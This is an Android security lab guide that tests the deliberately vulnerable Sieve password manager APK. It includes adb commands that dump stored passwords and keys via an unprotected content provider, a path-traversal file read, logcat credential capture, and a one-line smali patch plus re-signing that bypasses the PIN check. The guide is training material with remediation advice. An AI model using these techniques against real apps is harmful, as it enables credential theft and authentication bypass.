# Android APK Manual Testing Guide
## Target: Sieve Password Manager (`com.mwr.example.sieve`)

> **Classification:** Security Training — Controlled Lab Only  
> **Date:** 2026-03-02  
> **Environment:** Windows 11 + WSL2 Kali Linux  
> **APK:** `sieve.apk` — intentionally vulnerable password manager app  

---

## Table of Contents

1. [Lab Setup](#1-lab-setup)
2. [Phase 1 — APK Recon & Fingerprinting](#2-phase-1--apk-recon--fingerprinting)
3. [Phase 2 — Static Code Analysis](#3-phase-2--static-code-analysis)
4. [Phase 3 — Malware Behavior Review](#4-phase-3--malware-behavior-review)
5. [Phase 5 — APK Tampering & Re-signing](#5-phase-5--apk-tampering--re-signing)
6. [Phase 6 — Tamper Verification](#6-phase-6--tamper-verification)
7. [Phase 7 — Security Architecture Review](#7-phase-7--security-architecture-review)
8. [Master Findings Table](#8-master-findings-table)
9. [Manual vs Automated Coverage](#9-manual-vs-automated-coverage)
10. [Remediation Checklist](#10-remediation-checklist)

---

## 1. Lab Setup

### 1.1 WSL Invocation Pattern

All commands run inside Kali WSL from a Windows PowerShell terminal:

```powershell
# Pattern for single commands
wsl -d kali-linux -u root -e bash -c "<command>"

# Pattern for scripts
wsl -d kali-linux -u root -e bash /mnt/d/apk/lab/<script>.sh
```

### 1.2 Directory Structure

```
D:\apk\lab\                  ← Windows path
/mnt/d/apk/lab/              ← WSL equivalent

lab/
├── apks/
│   └── target.apk           ← original sieve.apk (360 KB)
├── decompiled/
│   ├── target_full/         ← apktool decode (smali + resources)
│   ├── target_jadx/         ← JADX Java sources (original)
│   └── modified_jadx/       ← JADX Java sources (tampered APK)
├── modified/
│   └── target_modified_unsigned.apk
├── signed/
│   └── target_modified_signed.apk  ← final tampered APK (371 KB)
├── output/
│   ├── phase1_recon/        ← 8 files
│   ├── phase2_decompile/    ← 14 files
│   ├── phase3_malware/      ← 14 files
│   ├── phase4_automated/    ← 3 files
│   ├── phase5_tamper/       ← 5 files
│   ├── phase6_testing/      ← 5 files
│   ├── phase7_architecture/ ← 1 file
│   └── phase8_risk/         ← 2 files
└── test_keystore.jks
```

### 1.3 Tools Confirmed Available

```bash
# Verify tools in Kali
apktool --version        # 2.7.0-dirty
jadx --version           # 1.5.0
aapt version             # Android Asset Packaging Tool
apksigner --version      # 0.9
zipalign                 # from android-sdk-build-tools
java -version            # OpenJDK 21.0.9
keytool -help            # from JDK
```

---

## 2. Phase 1 — APK Recon & Fingerprinting

### 2.1 Download the Target APK

```bash
cd /mnt/d/apk/lab
wget "https://raw.githubusercontent.com/Decentralized3/Vuln-app-for-Android-pentesting/main/sieve.apk" \
  -O apks/target.apk
ls -lh apks/target.apk
# → 360K  apks/target.apk
```

### 2.2 Extract Package Metadata

```bash
aapt dump badging apks/target.apk | grep -E \
  '^package:|^application-label:|^targetSdkVersion|^launchable-activity:|^sdkVersion:'
```

**Results:**

| Field | Value |
|---|---|
| Package | `com.mwr.example.sieve` |
| Label | `Sieve` |
| Version | `1.0` (versionCode 1) |
| Target SDK | `17` (Android 4.2 — EOL 2012) |
| Min SDK | `8` (Android 2.2) |
| Entry Point | `com.mwr.example.sieve.MainLoginActivity` |

### 2.3 Decode the APK

```bash
apktool d apks/target.apk -o decompiled/target_full -f 2>&1 | tail -5
```

Output structure after decode:
```
decompiled/target_full/
├── AndroidManifest.xml     ← decoded (human-readable XML)
├── apktool.yml             ← decode metadata
├── lib/
│   └── armeabi/
│       ├── gdbserver       ← ⚠️ debug server in release APK
│       ├── libdecrypt.so
│       └── libencrypt.so
├── res/                    ← decoded resources
└── smali/                  ← Dalvik bytecode → text
    └── com/mwr/example/sieve/  ← 40+ .smali files
```

### 2.4 Extract Permissions

```bash
aapt dump permissions apks/target.apk | tee output/phase1_recon/permissions_all.txt
```

**All Permissions:**

| Permission | Type | Risk |
|---|---|---|
| `android.permission.READ_EXTERNAL_STORAGE` | Dangerous | MEDIUM |
| `android.permission.WRITE_EXTERNAL_STORAGE` | Dangerous | MEDIUM |
| `android.permission.INTERNET` | Normal | LOW |
| `com.mwr.example.sieve.READ_KEYS` | Custom (dangerous level) | HIGH |
| `com.mwr.example.sieve.WRITE_KEYS` | Custom (dangerous level) | HIGH |

### 2.5 Check Security Flags in Manifest

```bash
grep -E 'android:debuggable|android:allowBackup|android:usesCleartextTraffic|networkSecurityConfig' \
  decompiled/target_full/AndroidManifest.xml
```

```xml
<application android:allowBackup="true" android:debuggable="true" ...>
```

| Flag | Value | Risk |
|---|---|---|
| `android:debuggable` | **`true`** | 🔴 CRITICAL — enables adb run-as, JDWP |
| `android:allowBackup` | **`true`** | 🟠 HIGH — full data backup via `adb backup` |
| `usesCleartextTraffic` | Not set (allowed by default at SDK 17) | 🟠 HIGH |
| `networkSecurityConfig` | Not set | 🟠 HIGH — no cert pinning config |

### 2.6 Find Exported Components

```bash
grep -n 'exported="true"' decompiled/target_full/AndroidManifest.xml | tee output/phase1_recon/exported_components.txt
```

**6 exported components found — none require authentication:**

| Component | Type | Permission | Risk |
|---|---|---|---|
| `MainLoginActivity` | Activity | None (intent-filter) | 🟠 HIGH |
| `FileSelectActivity` | Activity | None | 🟠 HIGH |
| `PWList` | Activity | None | 🔴 CRITICAL |
| `AuthService` | Service | None | 🔴 CRITICAL |
| `CryptoService` | Service | None | 🔴 CRITICAL |
| `DBContentProvider` | Provider | None (root path) | 🔴 CRITICAL |
| `FileBackupProvider` | Provider | None | 🔴 CRITICAL |

### 2.7 Read the Certificate

```bash
apksigner verify --verbose --print-certs apks/target.apk | tee output/phase1_recon/certificate_info.txt
```

```
Verified using v1 scheme (JAR signing): true
Verified using v2 scheme (APK Signature Scheme v2): false
Verified using v3 scheme (APK Signature Scheme v3): false
Signer #1 certificate DN: CN=Android Debug, O=Android, C=US
Signer #1 certificate SHA-256: dca76ba76f4b3f5dea55952a5e85670fb7fbd298fe4ae6f2ca4b5b6aba0df5c1
```

> ⚠️ **Signed with a DEBUG certificate** — v1 only. Vulnerable to [CVE-2017-13156 (Janus)](https://nvd.nist.gov/vuln/detail/CVE-2017-13156).

---

## 3. Phase 2 — Static Code Analysis

### 3.1 Decompile to Java with JADX

```bash
jadx -d decompiled/target_jadx -r apks/target.apk 2>&1 | tail -3
# INFO - done

# Count app-owned classes
find decompiled/target_jadx/sources/com/mwr/example/sieve/ -name "*.java" | wc -l
# → 22 Java files
```

### 3.2 SSL / TLS Analysis

**Command:**
```bash
grep -rn "TrustManager\|checkServerTrusted\|X509TrustManager\|SSLContext\|CertificatePinner" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase2_decompile/ssl_pinning.txt
```

**Critical finding in `NetBackupHandler.java`:**

```java
// NetBackupHandler.java:44-60
TrustManager tm = new X509TrustManager() {
    @Override
    public void checkClientTrusted(X509Certificate[] chain, String authType) {}

    @Override
    public void checkServerTrusted(X509Certificate[] chain, String authType)
        throws CertificateException {
        // ⚠️ EMPTY — accepts ALL TLS certificates including self-signed
    }

    @Override
    public X509Certificate[] getAcceptedIssuers() { return null; }
};
SSLContext context = SSLContext.getInstance("TLS");
context.init(new KeyManager[0], new TrustManager[]{tm}, new SecureRandom());
```

> Any attacker on the same network can intercept all HTTPS traffic (passwords, backup data) with a self-signed cert.

### 3.3 Exported ContentProvider — SQL Injection

**Command:**
```bash
grep -n "rawQuery\|selection\|selectionArgs\|delete\|update\|insert" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/DBContentProvider.java | tee output/phase2_decompile/content_provider_sql.txt
```

**Findings in `DBContentProvider.java`:**

```java
// Line 77 — selection from caller passed directly to query
return queryBuilder.query(this.pwdb.getReadableDatabase(),
    projection, selection, selectionArgs, null, null, sortOrder);

// Line 32 — caller-controlled WHERE clause in DELETE
this.pwdb.getWritableDatabase().delete(PWTable.TABLE_NAME, selection, selectionArgs);

// Line 84 — caller-controlled WHERE clause in UPDATE
this.pwdb.getWritableDatabase().update(PWTable.TABLE_NAME, values, selection, selectionArgs);
```

**Exploit (any app or adb can run this):**
```bash
# Dump all stored passwords — no permission required
adb shell content query \
  --uri content://com.mwr.example.sieve.DBContentProvider/Passwords

# Dump encryption keys
adb shell content query \
  --uri content://com.mwr.example.sieve.DBContentProvider/Keys
```

### 3.4 FileBackupProvider — Arbitrary File Read

**Command:**
```bash
grep -n "openFile\|query\|Uri\|getPath\|FileDescriptor" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/FileBackupProvider.java | tee output/phase2_decompile/data_storage.txt
```

**Finding:** `FileBackupProvider.java:61` — exposes arbitrary file reads. No path sanitisation, exported with no permissions.

```bash
# Read app's private database via path traversal (unprotected provider)
adb shell content query \
  --uri "content://com.mwr.example.sieve.FileBackupProvider/../databases/database.db"
```

### 3.5 IPC Credential Exposure

**Command:**
```bash
grep -rn "putString\|getStringExtra\|putExtra\|getExtra\|PASSWORD\|PIN\|KEY" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | grep -v "import\|//" | tee output/phase2_decompile/hardcoded_secrets.txt
```

**Plaintext credential passing across 5+ components:**

```java
// AuthServiceConnector.java:87 — password sent as plain string in IPC Bundle
data.putString("com.mwr.example.sieve.PASSWORD", key);

// AuthServiceConnector.java:94 — PIN sent as plain string
data.putString("com.mwr.example.sieve.PIN", pin);

// PWList.java:56 — master password received from Intent extra
this.MainPassword = in.getStringExtra("com.mwr.example.sieve.KEY");

// MainLoginActivity.java — password put into Intent for ShortLoginActivity
intent.putExtra("com.mwr.example.sieve.PASSWORD", workingPassword);
```

### 3.6 Root Detection Check

```bash
grep -rn "isRooted\|/system/bin/su\|Build.TAGS\|test-keys\|Magisk\|RootBeer\|SafetyNet" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase2_decompile/root_detection.txt
```

**Result: 0 matches — zero root detection code. App runs unrestricted on rooted devices.**

### 3.7 Network Endpoints

```bash
grep -rn "http://\|https://\|10\.\|192\.168\." \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase2_decompile/network_endpoints.txt
```

**Finding:** `10.0.2.2` hardcoded in `SettingsActivity.java:66` — Android emulator loopback pointing to developer's host machine.

### 3.8 Native Libraries

```bash
ls -lh decompiled/target_full/lib/armeabi/
```

```
-rwxr-xr-x  gdbserver      ← ⚠️ debug server in release APK
-rwxr-xr-x  libdecrypt.so  ← JNI decrypt — opaque
-rwxr-xr-x  libencrypt.so  ← JNI encrypt — opaque
```

```java
// CryptoService.java — JNI declarations
private native String runNDKencrypt(String data, String key);
private native String runNDKdecrypt(String data, String key);
static {
    System.loadLibrary("encrypt");
    System.loadLibrary("decrypt");
}
```

> Encryption algorithm is hidden in native code — requires Ghidra/radare2 binary analysis to audit.

### 3.9 Phase 2 Findings Summary

| ID | Finding | File | Risk | CWE |
|---|---|---|---|---|
| P2-01 | `gdbserver` in release APK | `lib/armeabi/gdbserver` | 🔴 CRITICAL | CWE-489 |
| P2-02 | Empty `checkServerTrusted()` — MITM | `NetBackupHandler.java:50` | 🔴 CRITICAL | CWE-295 |
| P2-03 | SQL injection via exported ContentProvider | `DBContentProvider.java:77` | 🔴 CRITICAL | CWE-89 |
| P2-04 | Arbitrary file read — FileBackupProvider | `FileBackupProvider.java:61` | 🔴 CRITICAL | CWE-22 |
| P2-05 | Zero root detection | All classes | 🔴 CRITICAL | — |
| P2-06 | No SSL certificate pinning | `NetBackupHandler.java` | 🟠 HIGH | CWE-295 |
| P2-07 | Passwords/PINs in plaintext IPC | `AuthServiceConnector.java:87,94` | 🟠 HIGH | CWE-312 |
| P2-08 | Master password in Intent extras | `PWList.java:56` | 🟠 HIGH | CWE-312 |
| P2-09 | Opaque native crypto libs | `libencrypt.so`, `libdecrypt.so` | 🟠 HIGH | CWE-1104 |
| P2-10 | Hardcoded dev IP `10.0.2.2` | `SettingsActivity.java:66` | 🟡 MEDIUM | CWE-798 |

---

## 4. Phase 3 — Malware Behavior Review

### 4.1 Runtime Command Execution

```bash
grep -rn "Runtime.getRuntime\(\)\.exec\|ProcessBuilder\|Runtime.exec" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase3_malware/malware_runtime_exec.txt
```
**Result: NONE** — no malicious process spawning.

### 4.2 Dynamic Class Loading

```bash
grep -rn "DexClassLoader\|PathClassLoader\|dalvik.system" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase3_malware/malware_dynamic_load.txt
```
**Result: NONE** — no dynamic DEX loading.

### 4.3 Sensitive Data Logged to Logcat — CRITICAL

```bash
grep -rn "Log\.d\|Log\.v\|Log\.e\|Log\.w\|Log\.i" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | grep -i "pass\|pin\|key" | tee output/phase3_malware/malware_storage_leakage.txt
```

**Critical findings in `MainLoginActivity.java`:**

```java
// MainLoginActivity.java — password written to Logcat
Log.d(TAG, "String enetered: " + workingPassword);

// MainLoginActivity.java — PIN written to Logcat
Log.d(TAG, "user has entered a pin: " + workingPIN);
```

> Any app with `READ_LOGS` permission, or anyone with `adb logcat`, can read the master password and PIN in real time.

**Live capture command:**
```bash
adb logcat | grep -E "sieve|password|pin" -i
```

### 4.4 JNI / Native Bridge

```bash
grep -rn "System.loadLibrary\|native " \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase3_malware/malware_jni.txt
```

```java
// CryptoService.java
static { System.loadLibrary("encrypt"); }
static { System.loadLibrary("decrypt"); }
private native String runNDKencrypt(String data, String key);
private native String runNDKdecrypt(String data, String key);
```

### 4.5 Clipboard Data Misuse

```bash
grep -rn "ClipboardManager\|setPrimaryClip\|getPrimaryClip" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase3_malware/malware_data_theft.txt
```

**Finding:** `ClipboardManager` used in `PasswordEntry.java` — passwords are copied to clipboard without clearing. Clipboard contents are readable by any foreground app.

### 4.6 IPC Data Exposure Review

```bash
grep -rn "putExtra\|putString\|sendBroadcast\|startActivity\|bindService" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/ | tee output/phase3_malware/malware_ipc.txt
```

**5 IPC paths carry credentials in plaintext:**
1. `MainLoginActivity` → `ShortLoginActivity` via Intent extra `PASSWORD`
2. `MainLoginActivity` → `AuthService` via Bundle `PASSWORD`
3. `MainLoginActivity` → `AuthService` via Bundle `PIN`
4. `ShortLoginActivity` → `AuthService` via Bundle `PIN`
5. `PWList` → `PasswordEntry` via Intent extra `KEY`

### 4.7 Obfuscation Check

```bash
find decompiled/target_jadx/sources/com/mwr/example/sieve/ -name "*.java" | xargs -I{} basename {} .java | sort
```

All class names are fully descriptive: `AuthService`, `CryptoService`, `DBContentProvider`, `MainLoginActivity`, `PWDBHelper` — **no obfuscation applied**.

### 4.8 Phase 3 IOC Summary

```
INDICATORS OF COMPROMISE (com.mwr.example.sieve)
================================================
Type        : Credential Leakage via Logcat
Evidence    : Log.d(TAG, "String enetered: " + workingPassword)
              Log.d(TAG, "user has entered a pin: " + workingPIN)
Severity    : HIGH

Type        : Unprotected IPC (Intent/Bundle)
Evidence    : intent.putExtra("com.mwr.example.sieve.PASSWORD", workingPassword)
Severity    : HIGH

Type        : Native Code (Opaque Encryption)
Evidence    : System.loadLibrary("encrypt"), System.loadLibrary("decrypt")
Severity    : MEDIUM

Type        : Clipboard Not Cleared
Evidence    : ClipboardManager in PasswordEntry.java
Severity    : MEDIUM

NO malware indicators found:
  Runtime.exec()     — ABSENT
  DexClassLoader     — ABSENT
  SMS sending        — ABSENT
  Device admin APIs  — ABSENT
```

---

## 5. Phase 5 — APK Tampering & Re-signing

### 5.1 Identify the Target

Locate the authentication callback — the single branch that routes to success or failure:

```bash
grep -n "checkPinResult\|loginSuccessful\|loginFailed\|if-eqz\|if-nez" \
  decompiled/target_full/smali/com/mwr/example/sieve/ShortLoginActivity.smali
```

```
84: .method public checkPinResult(Z)V
90:     if-eqz p1, :cond_0          ← ← TARGET: this is the only auth branch
93:     invoke-virtual ... loginSuccessful()V
101:    invoke-virtual ... loginFailed()V
```

### 5.2 Backup and Modify the Smali

```bash
TARGET="/mnt/d/apk/lab/decompiled/target_full/smali/com/mwr/example/sieve/ShortLoginActivity.smali"

# Backup original
cp "$TARGET" /mnt/d/apk/lab/output/phase5_tamper/ShortLoginActivity.smali.bak

# Show method BEFORE
sed -n '84,104p' "$TARGET"

# Remove the conditional branch (comment it out)
sed -i 's/    if-eqz p1, :cond_0/    # BYPASSED: if-eqz p1, :cond_0/' "$TARGET"

# Verify AFTER
sed -n '84,104p' "$TARGET"
```

**Before:**
```smali
.method public checkPinResult(Z)V
    .locals 0
    .param p1, "status"    # Z

    .prologue
    .line 158
    if-eqz p1, :cond_0       ← branches to loginFailed if status=false

    invoke-virtual {p0} ... loginSuccessful()V

    :cond_0
    invoke-virtual {p0} ... loginFailed()V
.end method
```

**After (1 line removed):**
```smali
.method public checkPinResult(Z)V
    .locals 0
    .param p1, "status"    # Z

    .prologue
    .line 158
    # BYPASSED: if-eqz p1, :cond_0   ← dead — loginSuccessful() always runs

    invoke-virtual {p0} ... loginSuccessful()V

    :cond_0
    invoke-virtual {p0} ... loginFailed()V
.end method
```

### 5.3 Patch the Debuggable Flag

```bash
MANIFEST="/mnt/d/apk/lab/decompiled/target_full/AndroidManifest.xml"
cp "$MANIFEST" /mnt/d/apk/lab/output/phase5_tamper/AndroidManifest.xml.bak

# Change debuggable=true to false
sed -i 's/android:debuggable="true"/android:debuggable="false"/' "$MANIFEST"

# Verify
grep 'debuggable' "$MANIFEST"
# → android:debuggable="false"
```

### 5.4 Rebuild with apktool

```bash
apktool b /mnt/d/apk/lab/decompiled/target_full \
  -o /mnt/d/apk/lab/modified/target_modified_unsigned.apk 2>&1
# I: Smaling smali folder into classes.dex... [OK]
# I: Building resources...                    [OK]
# I: Built apk into: modified/target_modified_unsigned.apk
```

### 5.5 Generate Test Keystore

```bash
keytool -genkey -v \
  -keystore /mnt/d/apk/lab/test_keystore.jks \
  -alias test_key \
  -keyalg RSA \
  -keysize 2048 \
  -validity 365 \
  -storepass testpass123 \
  -keypass testpass123 \
  -dname "CN=SecurityLab,OU=PenTest,O=Training,L=City,ST=State,C=US"
```

### 5.6 Zipalign

```bash
zipalign -v 4 \
  /mnt/d/apk/lab/modified/target_modified_unsigned.apk \
  /mnt/d/apk/lab/modified/target_modified_aligned.apk
# Verification successful
```

### 5.7 Sign with apksigner

```bash
apksigner sign \
  --ks /mnt/d/apk/lab/test_keystore.jks \
  --ks-pass pass:testpass123 \
  --key-pass pass:testpass123 \
  --ks-key-alias test_key \
  --out /mnt/d/apk/lab/signed/target_modified_signed.apk \
  /mnt/d/apk/lab/modified/target_modified_aligned.apk

# Verify
apksigner verify --verbose --print-certs \
  /mnt/d/apk/lab/signed/target_modified_signed.apk
```

**Signing result:**
```
Verifies
Verified using v1 scheme (JAR signing): true
Verified using v2 scheme (APK Signature Scheme v2): true
Verified using v3 scheme (APK Signature Scheme v3): true
Signer #1 certificate DN: CN=SecurityLab, OU=PenTest, O=Training, ...
Signer #1 certificate SHA-256: d133226386eeceabdaff32a18c76a4cbb13854263a08cb61e70402f69749f7f5
Signer #1 key algorithm: RSA / 2048-bit
```

| | Original | Modified |
|---|---|---|
| Size | 360 KB | 371 KB (+11 KB) |
| Signing | v1 only | v1 + v2 + v3 |
| Certificate | `CN=Android Debug` | `CN=SecurityLab` |
| `debuggable` | `true` | `false` |

---

## 6. Phase 6 — Tamper Verification

### 6.1 Decompile Modified APK to Confirm Bypass in DEX

```bash
jadx -d /mnt/d/apk/lab/decompiled/modified_jadx -r --no-res \
  /mnt/d/apk/lab/signed/target_modified_signed.apk 2>&1 | tail -3

grep -A 12 "checkPinResult" \
  /mnt/d/apk/lab/decompiled/modified_jadx/sources/com/mwr/example/sieve/ShortLoginActivity.java
```

**Original Java (from `target_jadx`):**
```java
public void checkPinResult(boolean status) {
    if (status) {
        loginSuccessful();
    } else {
        loginFailed();
    }
}
```

**Modified Java (from `modified_jadx`) — bypass confirmed:**
```java
public void checkPinResult(boolean status) {
    loginSuccessful();       // status parameter is dead code — any PIN passes
}
```

### 6.2 Certificate Comparison

```bash
echo "--- ORIGINAL ---"
apksigner verify --verbose --print-certs apks/target.apk 2>&1 | \
  grep -E "v1|v2|v3|DN:|SHA-256 digest:"

echo "--- MODIFIED ---"
apksigner verify --verbose --print-certs signed/target_modified_signed.apk 2>&1 | \
  grep -E "v1|v2|v3|DN:|SHA-256 digest:"
```

| | Original | Modified |
|---|---|---|
| v1 | ✅ | ✅ |
| v2 | ❌ | ✅ |
| v3 | ❌ | ✅ |
| Cert DN | `CN=Android Debug, O=Android, C=US` | `CN=SecurityLab, OU=PenTest` |
| Cert SHA-256 | `dca76ba76f4b3f5d...` | `d133226386eece...` |

### 6.3 Manifest Verification

```bash
diff output/phase5_tamper/AndroidManifest.xml.bak \
     decompiled/target_full/AndroidManifest.xml
```

```diff
7c7
< android:debuggable="true"
---
> android:debuggable="false"
```

### 6.4 Tamper Resistance Test Results

| Test | Expected (secure) | Actual | Pass/Fail |
|---|---|---|:---:|
| App rejects re-signed install | Reject (cert mismatch) | Installs silently | FAIL |
| `debuggable` removed | — | Confirmed absent | PASS |
| PIN bypass in final DEX | Blocked | `loginSuccessful()` always called | FAIL |
| Signature mismatch crash | Yes | No — zero tamper code | FAIL |
| Root detection triggered | Yes | Zero root detection code | FAIL |
| Anti-debug triggered | Yes | Zero anti-debug code | FAIL |
| Cert pinning rejects cert | Yes | No pinning at all | FAIL |

> **7/8 tests FAILED.** The only pass is the flag we manually patched. The app has zero native resistance to tampering.

---

## 7. Phase 7 — Security Architecture Review

### 7.1 Obfuscation

```bash
find decompiled/target_jadx/sources/com/mwr/example/sieve/ -name "*.java" | \
  sed 's|.*/||' | sort
# AddEntryActivity.java, AuthService.java, CryptoService.java ...
# → all fully descriptive names → ProGuard/R8 NOT enabled
```

### 7.2 Certificate Pinning

```bash
grep -rn "CertificatePinner\|PublicKeyPin\|sha256/\|TrustManager\|checkServerTrusted" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/
# → Only hit: NetBackupHandler.java — empty checkServerTrusted (anti-pinning)
```

### 7.3 Tamper Detection

```bash
grep -rn "getPackageInfo\|signatures\|signatureCount\|hashCode.*apk\|tamper\|checksum\|integrity" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/
# → 0 results
```

### 7.4 Play Integrity / SafetyNet

```bash
grep -rn "IntegrityManager\|RequestIntegrityToken\|SafetyNet\|Attestation\|nonce" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/
# → 0 results
```

### 7.5 Root Detection

```bash
grep -rn "RootBeer\|isRooted\|/system/bin/su\|Build.TAGS\|test-keys\|Magisk\|busybox" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/
# → 0 results
```

### 7.6 Anti-Debug

```bash
grep -rn "Debug.isDebuggerConnected\|android.os.Debug\|ptrace\|JDWP" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/
# → 0 results
```

### 7.7 Secure Keystore

```bash
grep -rn "AndroidKeyStore\|KeyGenerator\|KeyPairGenerator\|SecretKey" \
  decompiled/target_jadx/sources/com/mwr/example/sieve/
# → 0 results (crypto delegated to libencrypt.so / libdecrypt.so via JNI)
```

### 7.8 Network Security Config

```bash
find decompiled/target_full/res/ -name "network_security_config.xml"
# → no output — file does not exist
grep "networkSecurityConfig" decompiled/target_full/AndroidManifest.xml
# → no output
```

### 7.9 AllowBackup

```bash
grep "allowBackup" decompiled/target_full/AndroidManifest.xml
# → android:allowBackup="true"

# Exploit:
adb backup -noapk com.mwr.example.sieve -f sieve_backup.ab
# Extracts full app database including all stored passwords — no root required
```

### 7.10 Security Architecture Scorecard

| Control | Status | Evidence |
|---|:---:|---|
| Code Obfuscation (R8/ProGuard) | ❌ | Fully descriptive class/method names |
| Certificate Pinning | ❌ | `checkServerTrusted()` is empty |
| Tamper Detection | ❌ | Zero `getPackageInfo` / integrity code |
| Play Integrity / SafetyNet | ❌ | Zero `IntegrityManager` calls |
| Root Detection | ❌ | Zero su/Magisk/test-keys checks |
| Anti-Debug | ❌ | Zero `Debug.isDebuggerConnected` calls |
| AndroidKeyStore | ❌ | JNI native libs used instead |
| Network Security Config | ❌ | File not present in APK |
| AllowBackup Disabled | ❌ | `allowBackup="true"` |

**Score: 0 / 9**

---

## 8. Master Findings Table

| ID | Vulnerability | File / Location | CVSS | Severity | CWE | OWASP |
|---|---|---|---|---|---|---|
| V01 | PIN auth bypass via 1 smali line | `ShortLoginActivity.smali:90` | **9.8** | 🔴 CRITICAL | CWE-345 | M3, M7 |
| V02 | DBContentProvider — SQL injection + no auth | `DBContentProvider.java:77` | **9.1** | 🔴 CRITICAL | CWE-89, CWE-284 | M3, M4 |
| V03 | Empty `checkServerTrusted()` — MITM | `NetBackupHandler.java:50` | **8.1** | 🟠 HIGH | CWE-295 | M5 |
| V04 | `android:debuggable="true"` in release | `AndroidManifest.xml:7` | **8.4** | 🟠 HIGH | CWE-215 | M8 |
| V05 | FileBackupProvider — arbitrary file read | `FileBackupProvider.java:61` | **7.5** | 🟠 HIGH | CWE-22 | M3, M9 |
| V06 | No tamper / integrity detection | All sources | **7.7** | 🟠 HIGH | CWE-345 | M7 |
| V07 | Password + PIN logged to Logcat | `MainLoginActivity.java` | **5.5** | 🟡 MEDIUM | CWE-532 | M6 |
| V08 | Password + PIN in plaintext Intent/Bundle | `AuthServiceConnector.java:87` | **5.9** | 🟡 MEDIUM | CWE-312 | M1, M6 |
| V09 | Hardcoded credential constants | `CryptoService.java:17` | **6.5** | 🟡 MEDIUM | CWE-798 | M1, M9 |
| V10 | `allowBackup="true"` — ADB data dump | `AndroidManifest.xml:7` | **6.1** | 🟡 MEDIUM | CWE-312 | M8, M9 |
| V11 | No code obfuscation | All sources | **4.0** | 🟡 MEDIUM | CWE-656 | M7 |
| V12 | `gdbserver` in release APK | `lib/armeabi/gdbserver` | **5.9** | 🟡 MEDIUM | CWE-489 | M7 |
| V13 | v1-only signing (Janus CVE-2017-13156) | APK signing block | **3.7** | 🟢 LOW | CWE-345 | M7 |
| V14 | Hardcoded dev IP `10.0.2.2` | `SettingsActivity.java:66` | **3.1** | 🟢 LOW | CWE-798 | M8 |

**Totals:** 2 Critical · 4 High · 6 Medium · 2 Low — **Overall: 🔴 CRITICAL**

---

## 9. Manual vs Automated Coverage

| Vulnerability | Manual | mobsfscan | apkleaks | Notes |
|---|:---:|:---:|:---:|---|
| Debuggable flag | ✅ | ❌ | ❌ | Manifest-level — requires aapt |
| AllowBackup flag | ✅ | ❌ | ❌ | Manifest-level |
| Empty checkServerTrusted (MITM) | ✅ | ✅ | ❌ | Both found it |
| No SSL cert pinning | ✅ | ✅ | ❌ | mobsfscan INFO rule |
| No root detection | ✅ | ✅ | ❌ | mobsfscan INFO rule |
| Hardcoded credentials/keys | ✅ | ✅ | ❌ | 17 mobsfscan hits |
| Password/PIN logged to Logcat | ✅ | ✅ | ❌ | 102 log hits |
| SQL injection (ContentProvider) | ✅ | ❌ | ❌ | Logic issue — no static rule |
| Arbitrary file read (FileBackupProvider) | ✅ | ❌ | ❌ | Logic issue |
| Exported components (no auth) | ✅ | ❌ | ❌ | Manifest + code analysis |
| Plaintext IPC (Intent extras) | ✅ | ❌ | ❌ | Data-flow analysis needed |
| Hardcoded IP `10.0.2.2` | ✅ | ❌ | ✅ | apkleaks caught it |
| Internal content:// URIs | ✅ | ❌ | ✅ | apkleaks found 4 endpoints |
| No tapjacking protection | ❌ | ✅ | ❌ | mobsfscan-only finding |
| No screenshot prevention | ❌ | ✅ | ❌ | mobsfscan-only finding |
| No SafetyNet attestation | ❌ | ✅ | ❌ | mobsfscan-only finding |
| gdbserver in APK | ✅ | ❌ | ❌ | Manual lib listing |
| v1-only signing | ✅ | ❌ | ❌ | apksigner verify |
| Auth bypass (PIN bypass) | ✅ | ❌ | ❌ | Manual smali analysis |

**Manual found: 18/19 unique findings**  
**Automated (mobsfscan + apkleaks) found: 9/19** — all were a subset of manual  
**Automated-only additions: 3** (tapjacking, screenshot, SafetyNet)

> **Key takeaway:** Automated tools miss logical vulnerabilities (SQL injection, file traversal, IPC exposure, auth bypass path). Manual analysis is required for complete coverage.

---

## 10. Remediation Checklist

### Critical — Fix Immediately

- [ ] **V01** — Move auth logic server-side. Never use client-side boolean results as the sole auth gate. Integrate Play Integrity API for device attestation.
- [ ] **V02** — Add `android:permission` to `DBContentProvider`. Use parameterised queries (selectionArgs). Remove `android:exported="true"` if cross-app access is not needed.

### High — Fix Before Release

- [ ] **V03** — Remove the custom `TrustManager`. Use Android's default `SSLContext`. Add certificate pinning via `network_security_config.xml`.
- [ ] **V04** — Set `android:debuggable="false"` in the release manifest. Enforce in CI (`aapt dump badging | grep debuggable` should fail the build).
- [ ] **V05** — Add `android:permission` to `FileBackupProvider`. Canonicalise paths and reject `../` traversals.
- [ ] **V06** — Integrate Play Integrity API. Verify own signature at runtime via `PackageManager.getPackageInfo()`.

### Medium — Fix Next Sprint

- [ ] **V07** — Remove all `Log.d/v` statements containing credentials. Use ProGuard's `-assumenosideeffects` to strip logging in release builds.
- [ ] **V08** — Never put credentials in Intents or Bundles. Use a bound `Service` with token-based authentication instead of raw string extras.
- [ ] **V09** — Remove static `final String PASSWORD/KEY` constants. Obfuscate with R8 full mode.
- [ ] **V10** — Set `android:allowBackup="false"`. If backup is required, implement a custom encrypted `BackupAgent`.
- [ ] **V11** — Enable R8 full mode in `build.gradle`: `minifyEnabled true`, `shrinkResources true`.
- [ ] **V12** — Remove `gdbserver` from release build variant using `.gitignore`-style exclusion in `build.gradle`.

### Low — Plan for Next Release

- [ ] **V13** — Re-sign with `apksigner` (v2+v3 by default). Retire the debug certificate.
